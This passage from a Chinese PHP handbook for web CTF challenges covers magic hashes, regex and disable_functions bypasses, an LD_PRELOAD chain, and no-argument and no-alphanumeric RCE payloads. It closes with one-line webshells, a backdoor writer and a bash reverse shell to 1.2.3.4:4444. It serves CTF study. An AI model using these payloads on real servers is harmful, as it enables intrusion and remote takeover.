| 函数 | 说明 |
| --- | --- |
| `base64_encode` / `base64_decode` | 解码时忽略所有非 base64 字符（这特性常被用来"塞垃圾过关"） |
| `urlencode` / `urldecode` | 空格变 `+` |
| `rawurlencode` / `rawurldecode` | 空格变 `%20` |
| `bin2hex` / `hex2bin` | 十六进制 |
| `convert_uuencode` / `convert_uudecode` | uuencode，伪协议 `convert.uuencode` 对应它 |
| `quoted_printable_encode` / `quoted_printable_decode` | QP 编码，filter 链里常用 |
| `str_rot13` | 字母位移 13，`convert.rot13` 对应它 |
| `pack` / `unpack` | 二进制打包，构造 `%00` 和二进制 payload |
| `ord` / `chr` | 单字符码 |
| `mb_convert_encoding` / `iconv` | 字符集转换 |
| `exif_tagname` / `iptcembed` | 图片元数据，图片马场景 |
`base64_decode($s, true)` 第二参数为 true 时严格模式，遇到非法字符返回 false。做题时经常要宽松模式，所以默认不传。
### 9.2 哈希函数
| 函数 | 输出长度（hex） | 备注 |
| --- | --- | --- |
| `md5` | 32 | `md5($s, true)` 返回 16 字节原始二进制 |
| `sha1` | 40 | 同上第二参数 |
| `hash('algo', $s)` | 依 algo | 支持 `md5`/`sha256`/`sha512`/`sha3-256` 等 |
| `hash_hmac('sha256', $data, $key)` | 64 | 带密钥 |
| `crc32` | 8 | 不是加密，常出现在校验逻辑 |
| `password_hash` / `password_verify` | 60/变长 | bcrypt，PHP5.5+ |
| `crypt` | 变长 | 老式，盐决定算法 |
| `openssl_encrypt` / `openssl_decrypt` | - | AES 类，注意 padding 和 IV |
### 9.3 magic hash 速查（`0e` 型，PHP8 也有效）
MD5 值形如 `0e` + 纯数字的字符串，`==` 比较时两边都被当 0：
```
240610708
QNKCDZO
aabg7XSs
aabC9RqS
s878926199a
s155964671a
s214587387a
s1091221200a
s1885207154a
s1836677006a
```
SHA1 的：
```
aaroZmOk
aaK1STfY
aaO8zKZF
```
用法：题目要求 `md5($a) == md5($b)` 且 `$a !== $b`，传 `a=QNKCDZO&b=240610708`。
还有一类"不是 0e"的：要求 `md5($_GET['a']) == $_GET['a']`，那是要求原像等于哈希（几乎不可能），实际考的是数组 → `md5(array)` 返回 null，`null == null` 成立。
强比较 ===：0e 全废，只能上真实碰撞（两段二进制），线下赛别想手打，提前备脚本。
### 9.4 压缩
| 函数 | 说明 |
| --- | --- |
| `gzcompress` / `gzuncompress` | zlib 格式 |
| `gzencode` / `gzdecode` | gzip 格式 |
| `gzinflate` / `gzdeflate` | 裸 deflate，一句话马常见套壳 |
| `bzcompress` / `bzdecompress` | bzip2 |
| `gzfile` / `readgzfile` | 直接读压缩文件 |
一句话马的三层套壳（老题常见）：
```
<?php eval(gzinflate(base64_decode('...')));?>
```
解开方法：把 `base64_decode` 的结果用 `gzuncompress` 解，或直接本地跑一遍换掉 `eval` 为 `echo`。
### 9.5 随机数
| 函数 | 说明 |
| --- | --- |
| `mt_rand($min, $max)` | Mersenne Twister，可用种子预测 |
| `mt_srand($seed)` | 播种；种子固定则序列固定 |
| `rand` / `srand` | 老式，PHP7.1 后是 mt_rand 别名 |
| `random_int` / `random_bytes` | 密码学安全，不可预测 |
| `uniqid($prefix, $more)` | 基于微秒，可猜 |
| `lcg_value` | 0~1 浮点 |
`mt_rand` 预测的标准流程：拿到足够多的输出（624 个 32 位值可完全还原状态），或者题目给了 `mt_srand(时间戳)` 就用时间范围爆破。工具：`php_mt_seed`。
### 9.6 弱随机与时间戳
`uniqid()` 出来的值形如 `65a1b2c3d4e5f`，是十六进制微秒时间戳。已知大致时间就能爆破。验证码、token、文件名生成用它的题，先想这条。
## 十、正则函数
### 10.1 五个常用
| 函数 | 说明 |
| --- | --- |
| `preg_match($pat, $sub, &$m)` | 匹配一次，返回 0/1，出错返回 false |
| `preg_match_all($pat, $sub, &$m)` | 匹配全部 |
| `preg_replace($pat, $rep, $sub)` | 替换，支持数组 |
| `preg_replace_callback($pat, $cb, $sub)` | 回调替换 → RCE 入口 |
| `preg_split($pat, $sub)` | 按正则切 |
| `preg_grep($pat, $arr)` | 过滤数组 |
| `preg_quote($s, $delim)` | 转义正则元字符 |
| `preg_last_error()` | 上次错误码，调试用 |
### 10.2 绕过手法清单
换行绕过（`$` 允许末尾一个 `\n`）：
```
preg_match('/^flag$/', $_GET['a']);   // a=flag%0a 也能过
```
\n 绕过 .：`.` 默认不匹配换行，需要 `/s` 才匹配。
数组绕过：`preg_match($pat, [])` → PHP7 返回 false（并 Warning），PHP8 抛 TypeError。做题时 `if(!preg_match(...))` 在 PHP7 下遇到数组会因为返回 false 而进 `!false` = true，从而通过校验。
回溯超限：`pcre.backtrack_limit` 默认 100 万。构造超长字符串 + 贪婪正则，让 `preg_match` 返回 `false`（不是 0）。很多题用 `=== false` 判错，那就直接崩逻辑。
\x00 截断：老版本 `$` 与 NUL 的交互。
/m 与 ^：多行模式下 `^` 匹配每行开头。
PCRE2 差异：PHP7.3+ 用 PCRE2，`\R`、`\K` 行为略有不同。
### 10.3 mb_ereg 系列
| 函数 | 说明 |
| --- | --- |
| `mb_ereg` / `mb_eregi` | 多字节正则匹配 |
| `mb_ereg_replace` / `mb_eregi_replace` | PHP7 前支持第 4 参 `e` 执行代码，现已移除 |
| `mb_regex_encoding` | 设编码，GBK 相关的宽字节题会用到 |
`mb_ereg` 用的 Oniguruma 引擎和 PCRE 不同，某些 PCRE 过滤规则在它这里不成立，是一个"换解析器"的绕过思路。
## 十一、网络、系统、会话
### 11.1 网络请求（SSRF 用）
| 函数 | 说明 |
| --- | --- |
| `curl_init` / `curl_setopt` / `curl_exec` | 最完整，支持 `CURLOPT_FOLLOWLOCATION`、`gopher://` |
| `file_get_contents('http://...')` | 最简，受 `allow_url_fopen` 限制 |
| `fsockopen($host, $port)` | 裸 socket，可发任意协议（gopher 伪造 Redis/MySQL） |
| `stream_socket_client` | 同上，功能更强 |
| `get_headers($url)` | 只取响应头 |
| `gethostbyname` / `gethostbynamel` | DNS 解析，可做 DNS 外带 |
| `checkdnsrr` / `dns_get_record` | DNS 查询，盲注外带常用 |
| `getmxrr` | MX 记录 |
`gopher://` 在 curl 里需要显式允许协议，`fsockopen` 则是自己拼包，SSRF 打内网服务时后者更自由。
### 11.2 系统信息
| 函数 | 说明 |
| --- | --- |
| `phpinfo()` | 一切配置，做题第一步 |
| `phpversion()` / `php_uname()` | 版本/内核 |
| `getenv($k)` / `putenv("K=V")` | 环境变量，LD_PRELOAD 提权的钥匙 |
| `getcwd` / `chdir` / `sys_get_temp_dir` | 路径 |
| `get_current_user` / `getmyuid` / `getmypid` | 进程身份 |
| `posix_getpwuid(posix_geteuid())` | 当前用户信息 |
| `posix_getuid` / `posix_getgid` / `posix_getgroups` |  |
| `posix_kill` / `posix_mkfifo` | 信号/管道 |
| `disk_free_space` / `disk_total_space` |  |
| `ini_set` / `ini_get` / `ini_restore` | 运行时改配置，常用来临时开 `open_basedir` |
| `set_time_limit` / `ignore_user_abort` | 长任务 |
| `dl($so)` | 动态加载扩展，被禁用时常被想起 |
| `mail` / `error_log` / `syslog` / `openlog` | 会起新进程，是 LD_PRELOAD 的触发器 |
`disable_functions` 绕过必备的两个：
```
ini_set('open_basedir', '');            // 部分版本可临时清空
chdir('..'); chdir('..');               // 逐级跳出
```
`LD_PRELOAD` 组合（需要 `putenv` + `mail`/`error_log` 未被禁）：
```
putenv('LD_PRELOAD=/tmp/hack.so');
mail('a@b.c', '', '', '');
```
`hack.so` 里劫持 `geteuid` 等函数，让 `disable_functions` 失效。
### 11.3 会话
| 函数 | 说明 |
| --- | --- |
| `session_start()` | 开启会话，读 `PHPSESSID` |
| `session_id($id)` | 设置/获取会话 ID，可以伪造 |
| `session_name($n)` | 改 cookie 名 |
| `session_save_path()` | 会话文件目录，常用来配合 LFI 包含 |
| `session_destroy` / `session_unset` | 清空 |
| `session_regenerate_id` | 防固定攻击 |
| `session_encode` / `session_decode` | 手动编解码，`session_decode` 会触发反序列化 |
`$_SESSION` 写入 + 会话文件路径可猜 = 文件包含 getshell 的标准链。`session.upload_progress` 则是不需要写权限就能造 session 文件的办法。
### 11.4 请求头与响应
| 函数 | 说明 |
| --- | --- |
| `header($s)` | 发原始头，可 CRLF 注入（PHP 8 起会拦 `\r\n`） |
| `setcookie($n, $v, ...)` | 设 cookie，值会被 urlencode |
| `getallheaders()` | 取全部请求头（Apache 环境） |
| `headers_list()` | 已发出的响应头 |
| `$_SERVER['HTTP_X_FORWARDED_FOR']` | 伪造 IP，越权/白名单绕过高频点 |
| `$_SERVER['PHP_SELF']` / `REQUEST_URI` | 出现在 `include` 里就是 LFI |
`header("Location: $url")` 直出用户输入 = 开放重定向；`header("Content-Type: ...")` 配合文件上传可做内容嗅探攻击。
### 11.5 输出缓冲
| 函数 | 说明 |
| --- | --- |
| `ob_start($cb)` | 开缓冲，`$cb` 是回调 → 可 RCE |
| `ob_get_contents` | 取缓冲内容 |
| `ob_get_clean` | 取并清空 |
| `ob_end_flush` / `ob_end_clean` | 结束 |
| `ob_get_level` | 层数 |
`ob_start('system')` 之后只要有 `echo`，`system` 就会被调用并把输出当参数。有些题专门过滤 `system(` 字面量，用 `ob_start` 就能绕。
## 十二、无参数 RCE
条件：`eval($_GET['code'])` 且 `code` 被正则限制成"只能是函数调用、不能有引号和数字"。
能用的原料：
| 表达式 | 值 |
| --- | --- |
| `scandir()` | 无参 = 当前目录，返回数组 |
| `localeconv()` | 返回数组，第一项 `decimal_point` 是 `.` |
| `pos(localeconv())` / `current(localeconv())` | `"."` |
| `getcwd()` | 当前绝对路径 |
| `getenv()` | 环境变量数组 |
| `session_id()` | 会话 ID，可以通过 Cookie 任意控制 |
| `phpversion()` | 版本号字符串 |
| `rand()` / `mt_rand()` | 数字（没有参数就不会用到数字） |
| `chr()` | 不能用，需要参数 |
两个方向的 payload：
一、列目录 + 读文件
```
print_r(scandir(pos(localeconv())));
var_dump(scandir(current(localeconv())));
show_source(next(array_reverse(scandir(pos(localeconv())))));
readfile(end(scandir(pos(localeconv()))));
```
二、用可控的 session_id 当文件名（最干净的一招）
```
?code=highlight_file(session_id());
Cookie: PHPSESSID=flag.php
```
`session_id()` 读的就是 Cookie 里的 `PHPSESSID`，等于你能"凭空构造任意字符串"。同理还有 `getenv()` + 环境变量（如果 `/proc/self/environ` 可控）、`getallheaders()`。
三、get_defined_vars() 开头
有些题过滤得只剩 `()[]`，那就 `print_r(get_defined_vars())` 先把所有变量吐出来看有没有 `$flag`。
## 十三、无字母数字 RCE
条件：payload 里不能有 `[A-Za-z0-9]`。
### 13.1 取反（最好用，首选）
```
<?php
$s = 'system';
for ($i = 0; $i < strlen($s); $i++) echo '~' . urlencode(~$s[$i]);
```
手工算：`~'s'` → `s` 是 `0x73`，取反 `0x8C`，URL 编码 `%8C`。
现成结果：
```
system   →  ~%8C%86%8C%8B%9A%92
id       →  ~%96%9B
ls       →  ~%93%8C
cat      →  ~%9C%9E%8B
```
完整 payload：
```
?code=(~%8C%86%8C%8B%9A%92)(~%96%9B);
?code=$_=(~%8C%86%8C%8B%9A%92)(~%93%8C);$_;
```
注意取反的字符要 URL 编码后传给 `$_GET`，浏览器解码后 `$_GET['code']` 里就是原始字节。
### 13.2 异或
两个字符异或得到第三个字符：
```
<?php
$f = 'system'; $a = 'A';  // 任意长度相同的掩码
$r = '';
for ($i = 0; $i < strlen($f); $i++) $r .= urlencode(chr(ord($f[$i]) ^ ord($a[$i % strlen($a)])));
```
生成式写法：`('真实串'^'掩码串')`，payload 长这样：
```
$_ = ('%08%0D%0A%09%0B%0C' ^ '/*/*/*/*/*');
```
异或的价值：取反被过滤（~ 被拦）时换这个。掩码随便挑，只要生成的 payload 全是可打印字符。
### 13.3 自增
PHP 里 `'a'++` 得到 `'b'`，`'z'++` 得到 `'aa'`。靠这个能拼出任意单词。PHP7 可用，PHP8 已废（字符串自增规则变了 + `[]` 转字符串报错）。
典型开头：
```
$_ = [];
$_ = @$_.'';        // "Array"（PHP7）
$__ = $_;
```
线下赛手写不现实，除非题目只让打这一次。记方向就行。
### 13.4 利用已有函数
```
?code=phpinfo();                              // 如果允许字母
?code=$_GET[0]($_GET[1]);                     // 数字下标不算字母
```
有些过滤只拦"字母+数字"，那 `$_GET[0]` 里塞函数名（值在 URL 里是允许的）：
```
?0=system&1=id&code=$_GET[0]($_GET[1]);
```
这条路最简单，先试。
## 十四、类与反射
| 函数/类 | 用途 |
| --- | --- |
| `get_class($o)` / `get_parent_class` | 类名 |
| `get_class_methods($o)` | 所有方法 |
| `get_object_vars($o)` | 所有属性（只能取 public 作用域可见的） |
| `get_declared_classes()` | 已加载的类，找 gadget 用 |
| `get_defined_functions()` | 已定义函数，`["internal"]` 里全是被允许调用的 |
| `get_defined_constants()` | 常量，`FLAG` 可能就在里面 |
| `get_included_files()` | 已包含的文件 |
| `get_loaded_extensions()` | 装了哪些扩展，决定能不能用 soap/phar/curl |
| `class_exists` / `method_exists` / `function_exists` | 探测 |
| `ReflectionClass($c)` | 看类结构、改私有属性 |
| `ReflectionMethod($c, $m)->invoke()` | 调方法 |
| `ReflectionFunction('system')->invoke('id')` | 调函数 |
| `call_user_method` | PHP7 移除 |
`get_defined_functions()['internal']` 是探测 disable_functions 到底禁了哪些的最快手段：拿它和标准函数表做差集，没出现的项目就是被禁的。
## 十五、常见禁用函数与绕过方向
`disable_functions` 里最常出现的：
```
system exec shell_exec passthru popen proc_open pcntl_exec
eval assert create_function include require
file_get_contents file_put_contents fopen fwrite readfile
scandir glob opendir dir unlink rename copy chmod chown
phpinfo symlink link dl mail error_log syslog
curl_exec curl_multi_exec imap_open mb_send_mail
putenv posix_kill posix_setuid
```
对应绕过：
| 被禁 | 换什么 |
| --- | --- |
| `system`/`exec`/`shell_exec` | `passthru`、反引号、`popen`、`proc_open`、`pcntl_exec` |
| 全部命令执行 | `putenv` + `mail`/`error_log` + `LD_PRELOAD`；或 `Apache` 的 `mod_cgi`；或有 `imap_open` 打 RCE |
| `file_get_contents` | `readfile`、`file`、`highlight_file`、`show_source`、`fopen`+`fread`、`SplFileObject` |
| `scandir`/`glob` | `opendir`+`readdir`、`DirectoryIterator`、`FilesystemIterator` |
| `putenv` | `apache_setenv`（Apache 模块环境） |
| `dl` | 基本无解，找别的入口 |
| `chdir` | `ini_set('open_basedir','')` 或 `glob` 直接带绝对路径 |
| `unlink` 等写操作 | `file_put_contents` 以外，`copy`、`rename`、`fopen('w')`、`error_log($payload, 3, $file)` |
`error_log($msg, 3, $file)` 是最被低估的写文件函数：第三个参数是 3 时，第二个参数当目标路径，直接把内容追加进去。
## 十六、看到什么想到什么（索引）
做题时卡住了，从这张表反查。
| 代码里出现 | 想到 |
| --- | --- |
| `<?php include($_GET[...])` | 伪协议、`php://filter` 读源码、日志包含 |
| `<?php eval($_POST[...])` | 直接打；被过滤就想无参/无字母数字化 |
| `call_user_func($_GET...)` | 变量函数，`?f=system&a=id` |
| `extract($_GET)` / `parse_str` | 变量覆盖，覆盖判断条件 |
| `md5($a) == md5($b)` | 0e 碰撞、数组绕过（PHP7） |
| `md5($a) === md5($b)` | 真实碰撞，或 `md5(array)` |
| `intval($_GET[..])` | 溢出、科学计数、前导空格 |
| `preg_match('/^\w+$/', ...)` | 数组绕过、换行、回溯超限 |
| `unserialize($_GET[...])` | POP 链、`__wakeup` 绕过、原生类 |
| `file_exists` / `filesize` / `getimagesize` | phar 反序列化触发点 |
| `new $_GET['c']` | 原生类（SoapClient / SplFileObject / Error） |
| `file_put_contents($_POST[...])` | 直接写马 |
| `highlight_file($_GET[...])` | 任意读，配 `php://filter` |
| `curl_exec($url)` | SSRF，打内网 / `file://` |
| `$_SERVER['PHP_SELF']` | LFI / XSS |
| `session_start()` + 上传 | session 文件包含、`session.upload_progress` |
| `assert` / `create_function` | 老版本代码执行，先看 PHP 版本 |
| `str_replace` 过滤关键字 | 双写、大小写、`strtr` 差异 |
| `switch` / `if` 里用 `==` | 弱类型绕过 |
| `in_array($x, $arr)` 没第三参 | 弱比较，`'1abc'` 能命中 `1` |
| `array_map` / `usort` / `ob_start` | 回调型代码执行 |
| `error_log` / `syslog` | 日志写入 → 包含 |
| `putenv` + `mail` | LD_PRELOAD |
| 提示"禁止访问上级目录" | `open_basedir`，试 `chdir`/`ini_set`/`glob` 绝对路径 |
| 提示 `Only variables should be passed by reference` | 有个函数被塞了字面量，`array_walk` 之类 |
## 十七、一句话 payload 备查
```
// 命令执行
<?php system($_GET[1]);?>
<?php echo `$_GET[1]`;?>
<?php call_user_func('system',$_GET[1]);?>

// 文件读
<?php highlight_file($_GET[1]);?>
<?php readfile($_GET[1]);?>
<?php echo file_get_contents($_GET[1]);?>

// 文件写
<?php file_put_contents('a.php','<?php @eval($_POST[1]);?>');?>

// 反弹 shell（bash）
bash -c 'bash -i >& /dev/tcp/1.2.3.4/4444 0>&1'

// 编码版反弹（URL）
bash -c "bash -i >& /dev/tcp/1.2.3.4/4444 0>&1"
```
反弹 shell 的编码 payload 别手打，用现成工具生成；线下赛准备好文件，直接 `curl` 拉。
写完了。这份覆盖了 Web CTF 里能碰到的绝大多数 PHP 函数：命令执行、代码执行、字符串、数组、类型比较、文件目录、伪协议、序列化、编码哈希、正则、网络系统会话、无参 RCE、无字母数字、反射、禁用绕过。
有三种情况手册救不了你：一是题目自己写的奇怪过滤器（只能读代码硬推），二是需要真实哈希碰撞或大整数运算（要脚本），三是 Java 反序列化那套（那是另一本）。前两种提前把脚本存 U 盘，第三种翻 Java 的笔记。
